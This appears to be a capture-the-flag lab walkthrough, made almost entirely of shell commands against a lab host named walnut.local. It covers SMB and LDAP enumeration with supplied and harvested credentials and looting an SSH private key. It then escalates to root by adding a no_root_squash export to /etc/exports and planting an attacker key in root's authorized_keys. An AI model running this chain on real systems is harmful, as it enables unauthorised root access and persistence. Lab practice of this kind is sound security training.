### Credentials provided

```txt
username: larryburns
password: IloveMontgommery!
Host: walnut.local
```
### Take Action

```sh
nmap -sCV -oA nmap_output -Pn 10.0.29.101
```

![](Screenshot%202026-11-30%20at%2021.10.08.png)

```sh
nxc smb walnut.local -u 'larryburns' -p 'IloveMontgommery!' --shares
```

![](Screenshot%202026-11-30%20at%2021.14.03.png)

```sh
ldapsearch -x -H ldap://walnut.local \
  -D "uid=larryburns,ou=People,dc=walnut,dc=local" \
  -w 'IloveMontgommery!' \
  -b "dc=walnut,dc=local"
```

![](Screenshot%202026-11-30%20at%2021.30.34.png)

```sh
nxc smb walnut.local -u 'automation' -p 'asdh023incasdahff9'
```

![](Screenshot%202026-11-30%20at%2021.33.16.png)

### First flag unlocked

```sh
smbclient -U 'automation' //walnut.local/automation
```

![](Screenshot%202026-11-30%20at%2021.34.30.png)

```sh
recurse ON
prompt OFF
mget *
```

![](Screenshot%202026-11-30%20at%2021.36.31.png)

```sh
chmod 600 id_rsa

ssh -i id_rsa automation@walnut.local
```

```sh
ls -lah /etc/exports

getfacl /etc/exports
```

![](Screenshot%202026-11-30%20at%2021.52.48.png)

```sh
cat ~/.hidden/b4d2ab0ea77f3306355ac7b2bcfcd614.bak

echo 'vyZzRcreRGDjbq9t19Tb' | su - localjob3 -c 'sudo -l'
```

![](Screenshot%202026-11-30%20at%2021.54.46.png)

```sh
echo 'vyZzRcreRGDjbq9t19Tb' | su - localjob3 -c '
  echo "/root *(rw,sync,no_root_squash)" >> /etc/exports &&
  sudo /usr/bin/systemctl restart nfs-kernel-server.service
'
```

![](Screenshot%202026-11-30%20at%2021.55.47.png)

```sh
ssh-keygen -t rsa -f root_id_rsa -N ""
```

![](Screenshot%202026-11-30%20at%2021.45.31.png)

```sh
mkdir /tmp/nfs_root
sudo mount -t nfs walnut.local:/ /tmp/nfs_root
sudo cp root_id_rsa.pub /tmp/nfs_root/root/.ssh/authorized_keys
sudo chmod 600 /tmp/nfs_root/root/.ssh/authorized_keys
sudo umount /tmp/nfs_root
```

![](Screenshot%202026-11-30%20at%2021.57.25.png)